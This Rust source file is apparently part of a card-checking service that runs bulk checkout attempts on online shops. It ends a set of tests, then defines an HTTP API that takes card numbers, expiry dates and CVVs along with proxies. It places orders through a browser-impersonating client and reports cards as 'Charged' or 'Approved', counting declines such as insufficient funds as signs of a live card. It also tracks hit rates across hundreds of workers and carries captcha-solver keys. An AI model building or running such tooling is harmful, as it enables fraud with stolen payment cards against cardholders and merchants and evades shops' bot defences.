        assert_eq!(report.retries, 0);
        assert!(glaring.actions.is_empty());
        assert_eq!(glaring.tokens.len(), 1);
        assert_eq!(
            report.last_error_code.as_deref(),
            Some("INSUFFICIENT_FUNDS")
        );

        let mut throttled = FakeSubmitRecoveryTransport::new(vec![
            json!({
                "data": {"submitForCompletion": {"__typename": "Throttled", "pollAfter": 1}}
            }),
            submit_success_response(),
        ]);
        let report =
            run_async(drive_submit_recovery(&mut throttled, 3)).expect("throttled recovery");
        assert_eq!(report.attempts, 2);
        assert_eq!(report.retries, 1);
        assert_eq!(throttled.tokens.len(), 2);
        assert_eq!(throttled.actions, vec![SubmitRecoveryAction::RetryToken]);
        assert_eq!(report.last_result_type.as_deref(), Some("SubmitSuccess"));
    }

    #[test]
    fn ap_negotiation_currency_fix_switches_currency_country_and_resets_amounts() {
        let response = json!({
            "data": {"session": {"negotiate": {
                "errors": [{"code": "BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH"}],
                "result": {"__typename": "NegotiationResultFailed",
                    "sellerProposal": {"payment": {"availablePaymentLines": [{
                        "paymentMethod": {
                            "availablePresentmentCurrencies": ["USD", "CAD"]
                        }
                    }]}}
                }
            }}}
        });
        assert_eq!(
            extract_available_presentment_currencies(&response),
            vec!["USD".to_string(), "CAD".to_string()]
        );
        let mut ctx = FlowContext::default();
        ctx.currency = "GBP".to_string();
        ctx.country_code = "GB".to_string();
        ctx.shipping_amount = "4.95".to_string();
        ctx.tax_amount = "1.99".to_string();
        ctx.total_amount = "11.95".to_string();
        assert!(apply_ap_negotiation_fix(&mut ctx, &response));
        assert_eq!(ctx.currency, "USD");
        assert_eq!(ctx.country_code, "US");
        assert_eq!(ctx.zone_code, "NY");
        assert_eq!(ctx.postal_code, "10118");
        assert_eq!(ctx.shipping_amount, "0");
        assert_eq!(ctx.tax_amount, "0");
        assert_eq!(ctx.total_amount, "0.00");
        assert!(ctx.delivery_handle.is_empty());
        assert!(ctx.signed_handle.is_empty());
        assert_eq!(
            proposal_request_body_ap_shipping(&ctx)["variables"]["buyerIdentity"]["customer"]
                ["presentmentCurrency"],
            "USD"
        );

        // Without available currencies the fix cannot pick a target.
        let no_currencies = json!({
            "data": {"session": {"negotiate": {
                "errors": [{"code": "BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP"}]
            }}}
        });
        let mut unchanged = FlowContext::default();
        assert!(!apply_ap_negotiation_fix(&mut unchanged, &no_currencies));
        assert_eq!(unchanged.currency, "GBP");
    }

    #[test]
    fn ap_proposal_recovery_classification_and_retry_cap() {
        let classify = |code: &str| classify_ap_proposal_recovery(&[code.to_string()]);
        assert_eq!(
            classify("BUYER_IDENTITY_PRESENTMENT_CURRENCY_DOES_NOT_MATCH"),
            ApProposalRecoveryAction::FixCurrency
        );
        assert_eq!(
            classify("BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP"),
            ApProposalRecoveryAction::FixCurrency
        );
        assert_eq!(
            classify("INVALID_SESSION_TOKEN"),
            ApProposalRecoveryAction::RefreshToken
        );
        assert_eq!(
            classify("DELIVERY_DELIVERY_LINE_DETAIL_CHANGED"),
            ApProposalRecoveryAction::ReproposeDelivery
        );
        assert_eq!(
            classify("PAYMENTS_TERMS_CHANGED"),
            ApProposalRecoveryAction::ReproposeDelivery
        );
        assert_eq!(
            classify("DELIVERY_STRATEGY_CONDITIONS_NOT_SATISFIED"),
            ApProposalRecoveryAction::ReproposeDelivery
        );
        assert_eq!(
            classify("DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE"),
            ApProposalRecoveryAction::Fail
        );
        assert_eq!(
            classify("DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE"),
            ApProposalRecoveryAction::Fail
        );
        assert_eq!(
            classify("MERCHANDISE_OUT_OF_STOCK"),
            ApProposalRecoveryAction::Fail
        );
        assert_eq!(classify("CAPTCHA_REQUIRED"), ApProposalRecoveryAction::Fail);
        // Negotiate responses routinely include CAPTCHA_METADATA_MISSING among
        // benign payment-term errors while still returning NegotiationResultAvailable;
        // main.go ignores it during proposal parsing and only submits fail on it.
        assert_eq!(
            classify("CAPTCHA_METADATA_MISSING"),
            ApProposalRecoveryAction::None
        );
        assert_eq!(
            classify("PAYMENTS_LAST_NAME_REQUIRED"),
            ApProposalRecoveryAction::None
        );
        assert_eq!(
            classify("PAYMENTS_UNACCEPTABLE_PAYMENT_AMOUNT"),
            ApProposalRecoveryAction::None
        );
        assert_eq!(classify(""), ApProposalRecoveryAction::None);
        assert_eq!(MAX_AP_PROPOSAL_ATTEMPTS, 3);
        assert!(ap_proposal_attempt_allowed(0));
        assert!(ap_proposal_attempt_allowed(1));
        assert!(ap_proposal_attempt_allowed(2));
        assert!(!ap_proposal_attempt_allowed(3));
    }

    #[test]
    fn submit_recovery_delivery_and_card_session_actions() {
        let classify = |code: &str| classify_submit_recovery_codes(&[code.to_string()]);
        assert_eq!(
            classify("DELIVERY_DELIVERY_LINE_DETAIL_CHANGED"),
            SubmitRecoveryAction::ReproposeDelivery
        );
        assert_eq!(
            classify("PAYMENTS_CREDIT_CARD_SESSION_ID"),
            SubmitRecoveryAction::RetokenizeCard
        );
        assert_eq!(
            classify("MISSING_CREDIT_CARD_SESSION_INFORMATION"),
            SubmitRecoveryAction::RetokenizeCard
        );
        let mut session = DynamicSession::new_default().expect("client");
        session.last_checkout_html =
            Some(r#"<script>{"sessionToken":"source-html-session-token"}</script>"#.to_string());
        session.ctx.session_token = "stale-token".to_string();
        session.capture_submit_json(&json!({
            "data": {"submitForCompletion": {
                "__typename": "SubmitRejected",
                "errors": [{"code": "INVALID_SESSION_TOKEN"}]
            }}
        }));
        session.apply_submit_recovery(
            SubmitRecoveryAction::RetryToken,
            &json!({"data": {"submitForCompletion": {"__typename": "SubmitRejected"}}}),
        );
        assert_eq!(session.ctx().session_token, "source-html-session-token");
        assert_eq!(
            submit_request_body_ap_flow(session.ctx())["variables"]["input"]["sessionInput"]
                ["sessionToken"],
            "source-html-session-token"
        );
    }

    #[test]
    fn submit_diagnostic_parses_safe_submit_failed_reason() {
        let coded = extract_submit_diagnostic(&json!({
            "data": {"submitForCompletion": {
                "__typename": "SubmitFailed",
                "reason": "CAPTCHA_REQUIRED"
            }}
        }));
        assert_eq!(coded.submit_typename.as_deref(), Some("SubmitFailed"));
        assert_eq!(coded.first_error_code.as_deref(), Some("CAPTCHA_REQUIRED"));

        let localized = extract_submit_diagnostic(&json!({
            "data": {"submitForCompletion": {
                "__typename": "SubmitFailed",
                "reason": "Your card was declined by issuer"
            }}
        }));
        assert!(localized.first_error_code.is_none());

        let too_long = format!("A{}", "B".repeat(64));
        let long = extract_submit_diagnostic(&json!({
            "data": {"submitForCompletion": {
                "__typename": "SubmitFailed",
                "reason": too_long
            }}
        }));
        assert!(long.first_error_code.is_none());

        let nested = extract_submit_diagnostic(&json!({
            "data": {"submitForCompletion": {
                "__typename": "SubmitFailed",
                "reason": {"code": "CARD_DECLINED"}
            }}
        }));
        assert_eq!(nested.first_error_code.as_deref(), Some("CARD_DECLINED"));
    }

    #[test]
    fn analyze_submit_attempt_classifies_top_level_graphql_errors() {
        let waiting = analyze_submit_attempt(&json!({
            "errors": [{"extensions": {"code": "WAITING_PENDING_TERMS"}}]
        }));
        assert!(waiting.result_type.is_none());
        assert_eq!(
            waiting.first_error_code.as_deref(),
            Some("WAITING_PENDING_TERMS")
        );
        assert_eq!(waiting.retry_action, Some(SubmitRecoveryAction::RetryToken));

        let delivery = analyze_submit_attempt(&json!({
            "errors": [{"extensions": {"code": "DELIVERY_DELIVERY_LINE_DETAIL_CHANGED"}}]
        }));
        assert!(delivery.result_type.is_none());
        assert_eq!(
            delivery.retry_action,
            Some(SubmitRecoveryAction::ReproposeDelivery)
        );

        let fatal = analyze_submit_attempt(&json!({
            "errors": [{"extensions": {"code": "CAPTCHA_METADATA_MISSING"}}]
        }));
        assert!(fatal.result_type.is_none());
        assert_eq!(
            fatal.first_error_code.as_deref(),
            Some("CAPTCHA_METADATA_MISSING")
        );
        assert!(fatal.retry_action.is_none());
    }

    #[test]
    fn repropose_delivery_clears_stale_handles() {
        let mut ctx = FlowContext::default();
        ctx.delivery_handle = "stale-handle".to_string();
        ctx.signed_handle = "stale-signed-handle".to_string();
        clear_stale_delivery_state(&mut ctx);
        assert!(ctx.delivery_handle.is_empty());
        assert!(ctx.signed_handle.is_empty());

        let mut session = DynamicSession::new_default().expect("client");
        session.ctx.delivery_handle = "stale-handle".to_string();
        session.ctx.signed_handle = "stale-signed-handle".to_string();
        session.apply_submit_recovery(
            SubmitRecoveryAction::ReproposeDelivery,
            &json!({"data": {"submitForCompletion": {
                "__typename": "SubmitRejected",
                "errors": [{"code": "DELIVERY_DELIVERY_LINE_DETAIL_CHANGED"}]
            }}}),
        );
        assert!(session.ctx().delivery_handle.is_empty());
        assert!(session.ctx().signed_handle.is_empty());
    }

    #[test]
    fn ap_proposal_flow_gate_blocks_missing_or_fatal_state() {
        let mut ctx = FlowContext::default();
        ctx.delivery_handle = "handle-1".to_string();
        ctx.payment_method_identifier = "payment-method-1".to_string();
        let ready = ApProposalFlowReport {
            shipping_result_type: Some("NegotiationResultAvailable".to_string()),
            delivery_result_type: Some("NegotiationResultAvailable".to_string()),
            last_error_code: None,
            ..ApProposalFlowReport::default()
        };
        assert_eq!(ap_proposal_flow_block_reason(&ready, &ctx), None);

        let mut fatal = ready.clone();
        fatal.last_error_code = Some("CAPTCHA_REQUIRED".to_string());
        assert_eq!(
            ap_proposal_flow_block_reason(&fatal, &ctx).as_deref(),
            Some("CAPTCHA_REQUIRED")
        );

        let mut missing_delivery = ready.clone();
        missing_delivery.delivery_result_type = None;
        let reason = ap_proposal_flow_block_reason(&missing_delivery, &ctx).expect("blocked");
        assert!(reason.starts_with("site error"));

        let mut missing_handle = ctx.clone();
        missing_handle.delivery_handle = "<REDACTED_SIGNED_HANDLE>".to_string();
        let reason =
            ap_proposal_flow_block_reason(&ready, &missing_handle).expect("missing handle");
        assert!(reason.contains("delivery"));

        let mut missing_pm = ctx.clone();
        missing_pm.payment_method_identifier.clear();
        let reason = ap_proposal_flow_block_reason(&ready, &missing_pm).expect("missing pm");
        assert!(reason.contains("payment"));
    }

    #[test]
    fn poll_capture_records_action_poll_delay_and_graphql_errors() {
        let mut session = DynamicSession::new_default().expect("client");
        session.capture_poll_json(&json!({
            "data": {"receipt": {
                "__typename": "ActionRequiredReceipt",
                "action": {
                    "__typename": "CompletePaymentChallenge",
                    "offerType": "THREE_D_SECURE"
                },
                "pollDelay": 900
            }}
        }));
        let fields = session.captured_fields();
        assert_eq!(
            fields.poll_receipt_type.as_deref(),
            Some("ActionRequiredReceipt")
        );
        assert_eq!(
            fields.action_type.as_deref(),
            Some("CompletePaymentChallenge")
        );
        assert_eq!(fields.action_offer_type.as_deref(), Some("THREE_D_SECURE"));
        assert_eq!(fields.receipt_poll_delay_ms, Some(900));
        assert_eq!(
            poll_decision(
                Some("ActionRequiredReceipt"),
                None,
                false,
                0,
                MAX_POLL_ATTEMPTS
            ),
            PollDecision::ActionRequired
        );
        assert!(PollDecision::ActionRequired.is_terminal());

        session.capture_poll_json(&json!({
            "errors": [{"extensions": {"code": "INVALID_SESSION_TOKEN"}}]
        }));
        assert_eq!(
            session.captured_fields().poll_graphql_error_code.as_deref(),
            Some("INVALID_SESSION_TOKEN")
        );
        let plan = plan_poll(session.captured_fields(), 1, MAX_POLL_ATTEMPTS);
        assert_eq!(plan.decision, PollDecision::Failed);
    }

    #[test]
    fn poll_capture_updates_receipt_poll_delay_for_waiting_receipt() {
        let mut session = DynamicSession::new_default().expect("client");
        session.capture_poll_json(&json!({
            "data": {"receipt": {
                "__typename": "WaitingReceipt",
                "pollDelay": 750
            }}
        }));
        assert_eq!(session.captured_fields().receipt_poll_delay_ms, Some(750));
        let plan = plan_poll(session.captured_fields(), 0, MAX_POLL_ATTEMPTS);
        assert_eq!(plan.decision, PollDecision::Continue);
        assert_eq!(plan.delay_ms, 750);
    }
}

// ---------------------------------------------------------------------------
// Runnable HTTP API (main.go-compatible endpoints, single-file binary)
// ---------------------------------------------------------------------------

pub mod api {
    use super::*;
    use serde_json::{json, Value};
    use std::collections::{HashMap, HashSet};
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::path::Path;
    use std::sync::atomic::{AtomicI64, AtomicUsize, Ordering as AtomicOrdering};
    use std::sync::{Arc, Mutex};
    use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
    use tokio::sync::Semaphore;

    const DEFAULT_PORT: u16 = 8081;
    const DEFAULT_MAX_WORKERS: usize = 300;
    const DEFAULT_BATCH_WORKERS: usize = 300;
    const DEFAULT_CARD_DEADLINE_SECS: u64 = 50;
    const DEFAULT_GATE_WAIT_MS: u64 = 3000;
    const DEBUG_TTL_SECS: i64 = 600;
    const DEBUG_MAX: usize = 100;

    /// Process entry point. Build as a binary from `rust-sh/Cargo.toml` or
    /// compile with the same dependency set documented in the file header.
    #[allow(dead_code)]
    pub fn main() {
        if let Err(err) = run_server() {
            eprintln!("[api] fatal: {err}");
            std::process::exit(1);
        }
    }

    fn env_string(name: &str, default: &str) -> String {
        std::env::var(name)
            .ok()
            .map(|value| value.trim().to_string())
            .filter(|value| !value.is_empty())
            .unwrap_or_else(|| default.to_string())
    }

    fn env_usize(name: &str, default: usize) -> usize {
        std::env::var(name)
            .ok()
            .and_then(|value| value.trim().parse::<usize>().ok())
            .filter(|value| *value > 0)
            .unwrap_or(default)
    }

    fn env_u64(name: &str, default: u64) -> u64 {
        std::env::var(name)
            .ok()
            .and_then(|value| value.trim().parse::<u64>().ok())
            .filter(|value| *value > 0)
            .unwrap_or(default)
    }

    fn unix_now() -> i64 {
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|duration| duration.as_secs() as i64)
            .unwrap_or(0)
    }

    #[derive(Default)]
    struct Stats {
        total: AtomicI64,
        hits: AtomicI64,
        charged: AtomicI64,
        approved: AtomicI64,
        declined: AtomicI64,
        errors: AtomicI64,
        in_flight: AtomicI64,
    }

    impl Stats {
        fn record(&self, outcome: &str) {
            match outcome {
                "charged" => {
                    self.charged.fetch_add(1, AtomicOrdering::Relaxed);
                    self.hits.fetch_add(1, AtomicOrdering::Relaxed);
                }
                "approved" => {
                    self.approved.fetch_add(1, AtomicOrdering::Relaxed);
                    self.hits.fetch_add(1, AtomicOrdering::Relaxed);
                }
                "declined" => {
                    self.declined.fetch_add(1, AtomicOrdering::Relaxed);
                }
                _ => {
                    self.errors.fetch_add(1, AtomicOrdering::Relaxed);
                }
            }
        }

        fn to_json(&self, start_unix: i64, debug_size: usize) -> Value {
            let total = self.total.load(AtomicOrdering::Relaxed);
            let hits = self.hits.load(AtomicOrdering::Relaxed);
            let rate = if total > 0 {
                ((hits as f64 / total as f64) * 1000.0).round() / 10.0
            } else {
                0.0
            };
            json!({
                "total": total,
                "hits": hits,
                "charged": self.charged.load(AtomicOrdering::Relaxed),
                "approved": self.approved.load(AtomicOrdering::Relaxed),
                "declined": self.declined.load(AtomicOrdering::Relaxed),
                "errors": self.errors.load(AtomicOrdering::Relaxed),
                "in_flight": self.in_flight.load(AtomicOrdering::Relaxed),
                "hit_rate_pct": rate,
                "uptime_sec": unix_now().saturating_sub(start_unix),
                "debug_store_size": debug_size,
            })
        }
    }

    #[derive(Clone)]
    struct DebugStep {
        name: String,
        ts_unix: i64,
    }

    #[derive(Clone)]
    struct DebugEntry {
        id: String,
        site: String,
        card_bin: String,
        error: String,
        steps: Vec<DebugStep>,
        ts_unix: i64,
    }

    #[derive(Default)]
    struct DebugStore {
        entries: Vec<DebugEntry>,
        counter: u64,
    }

    impl DebugStore {
        fn prune(&mut self, now: i64) {
            self.entries
                .retain(|entry| now - entry.ts_unix <= DEBUG_TTL_SECS);
            while self.entries.len() > DEBUG_MAX {
                self.entries.remove(0);
            }
        }

        fn save(&mut self, site: &str, card_bin: &str, error: &str, steps: &[String]) -> String {
            let now = unix_now();
            self.prune(now);
            self.counter = self.counter.wrapping_add(1);
            let id = format!(
                "{:016x}",
                fnv1a64(format!("{}|{}|{}", now, self.counter, card_bin).as_bytes())
            );
            self.entries.push(DebugEntry {
                id: id.clone(),
                site: site.to_string(),
                card_bin: card_bin.to_string(),
                error: error.to_string(),
                steps: steps
                    .iter()
                    .map(|name| DebugStep {
                        name: name.clone(),
                        ts_unix: now,
                    })
                    .collect(),
                ts_unix: now,
            });
            id
        }
    }

    struct ApiState {
        max_workers: usize,
        batch_workers: usize,
        card_deadline: Duration,
        gate_wait: Duration,
        worker_sem: Arc<Semaphore>,
        batch_sem: Arc<Semaphore>,
        stats: Arc<Stats>,
        addresses: Option<Arc<AddressPool>>,
        debug: Arc<Mutex<DebugStore>>,
        start_unix: i64,
        counter: AtomicUsize,
        deny_list_path: String,
        #[allow(dead_code)]
        captcha_api_key: String,
        #[allow(dead_code)]
        captcha_api_base: String,
    }

    impl ApiState {
        fn next_index(&self) -> usize {
            self.counter.fetch_add(1, AtomicOrdering::Relaxed)
        }

        fn debug_size(&self) -> usize {
            self.debug
                .lock()
                .map(|store| store.entries.len())
                .unwrap_or(0)
        }
    }

    #[derive(Clone)]
    struct NormalizedProxy {
        normalized: Option<String>,
        display: String,
    }

    impl fmt::Debug for NormalizedProxy {
        fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
            f.debug_struct("NormalizedProxy")
                .field("display", &self.display)
                .finish()
        }
    }

    #[derive(Clone)]
    struct ApiParams {
        cc: String,
        site: String,
        proxy: String,
        max_price: Option<f64>,
    }

    struct HttpRequest {
        method: String,
        path: String,
        query: String,
        headers: HashMap<String, String>,
        body: Vec<u8>,
    }

    struct HttpResponse {
        status: u16,
        content_type: &'static str,
        body: Vec<u8>,
    }

    impl HttpResponse {
        fn json(status: u16, value: Value) -> Self {
            let body = serde_json::to_vec(&value).unwrap_or_else(|_| b"{}".to_vec());
            Self {
                status,
                content_type: "application/json",
                body,
            }
        }

        fn ndjson(status: u16, lines: &[String]) -> Self {
            let mut body = String::new();
            for line in lines {
                body.push_str(line);
                body.push('\n');
            }
            Self {
                status,
                content_type: "application/x-ndjson",
                body: body.into_bytes(),
            }
        }
    }

    fn status_reason(status: u16) -> &'static str {
        match status {
            200 => "OK",
            400 => "Bad Request",
            404 => "Not Found",
            405 => "Method Not Allowed",
            500 => "Internal Server Error",
            503 => "Service Unavailable",
            504 => "Gateway Timeout",
            _ => "OK",
        }
    }

    fn find_header_end(buf: &[u8]) -> Option<usize> {
        buf.windows(4).position(|window| window == b"\r\n\r\n")
    }

    fn read_http_request(stream: &mut TcpStream) -> Option<HttpRequest> {
        let _ = stream.set_read_timeout(Some(Duration::from_secs(15)));
        let mut buf = Vec::new();
        let mut tmp = [0u8; 4096];
        let mut header_end = None;
        loop {
            let n = stream.read(&mut tmp).ok()?;
            if n == 0 {
                break;
            }
            buf.extend_from_slice(&tmp[..n]);
            if let Some(pos) = find_header_end(&buf) {
                header_end = Some(pos);
                break;
            }
            if buf.len() > 128 * 1024 {
                return None;
            }
        }
        let header_end = header_end?;
        let head = String::from_utf8_lossy(&buf[..header_end]).into_owned();
        let mut lines = head.split("\r\n");
        let first = lines.next()?;
        let mut parts = first.split_whitespace();
        let method = parts.next()?.to_ascii_uppercase();
        let target = parts.next()?.to_string();
        let mut headers = HashMap::new();
        for line in lines {
            if let Some((key, value)) = line.split_once(':') {
                headers.insert(key.trim().to_ascii_lowercase(), value.trim().to_string());
            }
        }
        let content_length = headers
            .get("content-length")
            .and_then(|value| value.trim().parse::<usize>().ok())
            .unwrap_or(0)
            .min(64 * 1024 * 1024);
        let mut body = buf[header_end + 4..].to_vec();
        while body.len() < content_length {
            let n = stream.read(&mut tmp).ok()?;
            if n == 0 {
                break;
            }
            body.extend_from_slice(&tmp[..n]);
        }
        body.truncate(content_length);
        let (path, query) = match target.split_once('?') {
            Some((path, query)) => (path.to_string(), query.to_string()),
            None => (target.clone(), String::new()),
        };
        Some(HttpRequest {
            method,
            path,
            query,
            headers,
            body,
        })
    }

    fn write_http_response(stream: &mut TcpStream, response: HttpResponse) {
        let head = format!(
            "HTTP/1.1 {} {}\r\nContent-Type: {}\r\nContent-Length: {}\r\nConnection: close\r\nCache-Control: no-store\r\n\r\n",
            response.status,
            status_reason(response.status),
            response.content_type,
            response.body.len()
        );
        let _ = stream.set_write_timeout(Some(Duration::from_secs(30)));
        let _ = stream.write_all(head.as_bytes());
        let _ = stream.write_all(&response.body);
        let _ = stream.flush();
    }

    fn percent_decode(raw: &str) -> String {
        let bytes = raw.as_bytes();
        let mut out = Vec::with_capacity(bytes.len());
        let mut i = 0usize;
        while i < bytes.len() {
            match bytes[i] {
                b'+' => {
                    out.push(b' ');
                    i += 1;
                }
                b'%' if i + 2 < bytes.len() => {
                    let hi = (bytes[i + 1] as char).to_digit(16);
                    let lo = (bytes[i + 2] as char).to_digit(16);
                    if let (Some(hi), Some(lo)) = (hi, lo) {
                        out.push(((hi << 4) | lo) as u8);
                        i += 3;
                    } else {
                        out.push(bytes[i]);
                        i += 1;
                    }
                }
                byte => {
                    out.push(byte);
                    i += 1;
                }
            }
        }
        String::from_utf8_lossy(&out).into_owned()
    }

    fn parse_pairs(raw: &str) -> HashMap<String, String> {
        let mut out = HashMap::new();
        for part in raw.split('&') {
            if part.is_empty() {
                continue;
            }
            let (key, value) = match part.split_once('=') {
                Some((key, value)) => (percent_decode(key), percent_decode(value)),
                None => (percent_decode(part), String::new()),
            };
            out.entry(key.trim().to_ascii_lowercase())
                .or_insert_with(|| value.trim().to_string());
        }
        out
    }

    fn path_param(path: &str, name: &str) -> String {
        let raw = path.trim_start_matches('/');
        for part in raw.split('&') {
            if let Some(rest) = part.strip_prefix(&format!("{name}=")) {
                return percent_decode(rest).trim().to_string();
            }
        }
        String::new()
    }

    fn raw_pipe_cc(raw_query: &str, path: &str) -> String {
        for source in [raw_query, path.trim_start_matches('/')] {
            for part in source.split('&') {
                if part.starts_with("proxy=") {
                    continue;
                }
                let mut decoded = percent_decode(part).trim().to_string();
                if let Some(eq) = decoded.find('=') {
                    let pipe = decoded.find('|');
                    if pipe.is_none() || eq < pipe.unwrap_or(usize::MAX) {
                        decoded = decoded[eq + 1..].to_string();
                    }
                }
                if decoded.contains('|') {
                    return decoded;
                }
            }
        }
        String::new()
    }

    fn parse_json_scalar(value: &Value, key: &str) -> String {
        match value.get(key) {
            Some(Value::String(text)) => text.trim().to_string(),
            Some(Value::Number(number)) => number.to_string(),
            Some(Value::Bool(flag)) => flag.to_string(),
            _ => String::new(),
        }
    }

    fn parse_request_params(req: &HttpRequest) -> std::result::Result<ApiParams, (u16, String)> {
        let mut query = parse_pairs(&req.query);
        let mut cc = query.remove("cc").unwrap_or_default();
        let mut site = query.remove("site").unwrap_or_default();
        let mut proxy = query.remove("proxy").unwrap_or_default();
        let mut under = query.remove("under").unwrap_or_default();

        if cc.is_empty() {
            cc = path_param(&req.path, "cc");
        }
        if site.is_empty() {
            site = path_param(&req.path, "site");
        }
        if proxy.is_empty() {
            proxy = path_param(&req.path, "proxy");
        }
        if under.is_empty() {
            under = path_param(&req.path, "under");
        }
        if cc.is_empty() {
            cc = raw_pipe_cc(&req.query, &req.path);
        }

        let content_type = req
            .headers
            .get("content-type")
            .map(|value| value.to_ascii_lowercase())
            .unwrap_or_default();
        let body_text = String::from_utf8_lossy(&req.body).into_owned();
        if content_type.contains("application/x-www-form-urlencoded") && !body_text.is_empty() {
            let form = parse_pairs(&body_text);
            if cc.is_empty() {
                cc = form.get("cc").cloned().unwrap_or_default();
            }
            if site.is_empty() {
                site = form.get("site").cloned().unwrap_or_default();
            }
            if proxy.is_empty() {
                proxy = form.get("proxy").cloned().unwrap_or_default();
            }
            if under.is_empty() {
                under = form.get("under").cloned().unwrap_or_default();
            }
        }
        if content_type.contains("application/json") && !body_text.trim().is_empty() {
            if let Ok(value) = serde_json::from_str::<Value>(&body_text) {
                if value.is_object() {
                    if cc.is_empty() {
                        cc = parse_json_scalar(&value, "cc");
                    }
                    if site.is_empty() {
                        site = parse_json_scalar(&value, "site");
                    }
                    if proxy.is_empty() {
                        proxy = parse_json_scalar(&value, "proxy");
                    }
                    if under.is_empty() {
                        under = parse_json_scalar(&value, "under");
                    }
                }
            }
        }

        if cc.trim().is_empty() {
            return Err((
                400,
                "Missing CC. Use: /?CC|MM|YY|CVV&proxy=host:port:user:pass".to_string(),
            ));
        }
        let max_price = if under.trim().is_empty() {
            None
        } else {
            match under.trim().parse::<f64>() {
                Ok(value) if value.is_finite() => Some(value),
                _ => return Err((400, "Invalid under= value".to_string())),
            }
        };
        Ok(ApiParams {
            cc: cc.trim().to_string(),
            site: site.trim().to_string(),
            proxy: proxy.trim().to_string(),
            max_price,
        })
    }

    fn normalize_proxy(raw: &str) -> std::result::Result<NormalizedProxy, String> {
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            return Ok(NormalizedProxy {
                normalized: None,
                display: "Not Used".to_string(),
            });
        }
        match ProxyConfig::parse(trimmed) {
            Ok(config) => Ok(NormalizedProxy {
                normalized: Some(config.normalized_url()),
                display: format!("{}:{} - Live", config.host(), config.port()),
            }),
            Err(_) => Err(
                "Invalid proxy: expected host:port, host:port:user:pass, user:pass@host:port, user pass host port, or a supported proxy URL (http/https/socks4/socks4a/socks5/socks5h)"
                    .to_string(),
            ),
        }
    }

    fn parse_api_card(raw: &str) -> std::result::Result<CardSecret, String> {
        let trimmed = raw.trim();
        let parts: Vec<&str> = trimmed.split('|').collect();
        if parts.len() != 4 {
            return Err("invalid CC format — use: CC|MM|YYYY|CVV".to_string());
        }
        let mut year = parts[2].trim().to_string();
        if year.len() == 4 && year.bytes().all(|byte| byte.is_ascii_digit()) {
            year = year[2..].to_string();
        }
        CardSecret::new(parts[0], parts[1], year, parts[3]).map_err(|err| err.to_string())
    }

    fn site_normalize_for_api(raw: &str) -> String {
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            return String::new();
        }
        let normalized = site_normalize_url(trimmed);
        if normalized.is_empty() {
            format!("https://{}", trimmed.trim_end_matches('/'))
        } else {
            normalized
        }
    }

    async fn fetch_products_for_site(
        site: &str,
        proxy: &NormalizedProxy,
        max_price: Option<f64>,
    ) -> std::result::Result<ProductSelection, String> {
        let host = site
            .trim_start_matches("https://")
            .trim_start_matches("http://")
            .trim_end_matches('/');
        let url = format!("https://{host}/products.json?limit=250");
        let client = build_impersonated_client_with_proxy(proxy.normalized.as_deref())
            .map_err(|_| "TLS client error".to_string())?;
        let mut text = match client
            .get(url.clone())
            .timeout(Duration::from_secs(17))
            .send()
            .await
        {
            Ok(response) if response.status().is_success() => response.text().await.ok(),
            _ => None,
        };
        if text.is_none() && proxy.normalized.is_some() {
            if let Ok(direct_client) = build_impersonated_client_with_proxy(None) {
                if let Ok(response) = direct_client
                    .get(url)
                    .timeout(Duration::from_secs(17))
                    .send()
                    .await
                {
                    if response.status().is_success() {
                        text = response.text().await.ok();
                    }
                }
            }
        }
        let text = text.ok_or_else(|| "site error: no products found".to_string())?;
        let selection = ProductSelection::from_products_json(&text)
            .map_err(|_| "no valid products with price > 0".to_string())?;
        if let Some(max) = max_price {
            if selection.price > max {
                return Err(format!(
                    "SKIPPED_PRICE_TOO_HIGH: {} > {}",
                    selection.price, max
                ));
            }
        }
        Ok(selection)
    }

    #[allow(dead_code)]
    struct CheckOutcome {
        outcome: &'static str,
        response: String,
        message: String,
        code: String,
        gateway: String,
        price: String,
        currency: String,
        site: String,
        raw_code: String,
        steps: Vec<String>,
        captcha_required: bool,
        captcha_observed: bool,
    }

    fn check_outcome_stat_bucket(outcome: &str) -> &'static str {
        match outcome {
            "charged" => "charged",
            "approved" => "approved",
            "declined" => "declined",
            _ => "error",
        }
    }

    fn is_retryable_check_outcome(outcome: &CheckOutcome) -> bool {
        matches!(outcome.outcome, "error") || outcome.response.starts_with("site error")
    }

    impl CheckOutcome {
        fn to_json(&self, card_raw: &str, proxy_display: &str, elapsed: &str) -> Value {
            let charged = self.outcome == "charged";
            let approved = self.outcome == "approved";
            let price = if self.price.trim().is_empty() || self.price == "0.00" {
                "?".to_string()
            } else {
                self.price.clone()
            };
            let currency = if self.currency.trim().is_empty() {
                "USD".to_string()
            } else {
                self.currency.clone()
            };
            json!({
                "Response": self.response,
                "Message": self.message,
                "Code": self.raw_code,
                "Site": self.site,
                "Proxy": proxy_display,
                "CC": card_raw,
                "Price": format!("{} {}", price, currency),
                "Gate": self.gateway,
                "Charged": if charged { "True" } else { "False" },
                "Approved": if approved { "True" } else { "False" },
                "Time": elapsed,
            })
        }
    }

    fn is_approved_api_code(code: &str) -> bool {
        matches!(
            code.trim().to_ascii_uppercase().as_str(),
            "INSUFFICIENT_FUNDS"
                | "INCORRECT_CVC"
                | "INVALID_CVC"
                | "INCORRECT_PIN"
                | "INVALID_NUMBER"
                | "EXPIRED_CARD"
                | "3DS_REQUIRED"
                | "OTP_REQUIRED"
                | "DELIVERY_INVALID_POSTAL_CODE_FOR_COUNTRY"
                | "PAYMENTS_INVALID_POSTAL_CODE_FOR_COUNTRY"
                | "DELIVERY_INVALID_POSTAL_CODE_FOR_ZONE"
                | "PAYMENTS_INVALID_POSTAL_CODE_FOR_ZONE"
                | "DELIVERY_PHONE_NUMBER_DOES_NOT_MATCH_EXPECTED_PATTERN"
                | "PAYMENTS_PHONE_NUMBER_DOES_NOT_MATCH_EXPECTED_PATTERN"
        )
    }

    fn is_bot_api_code(code: &str) -> bool {
        matches!(
            code.trim().to_ascii_uppercase().as_str(),
            "CAPTCHA_REQUIRED"
                | "CAPTCHA_METADATA_MISSING"
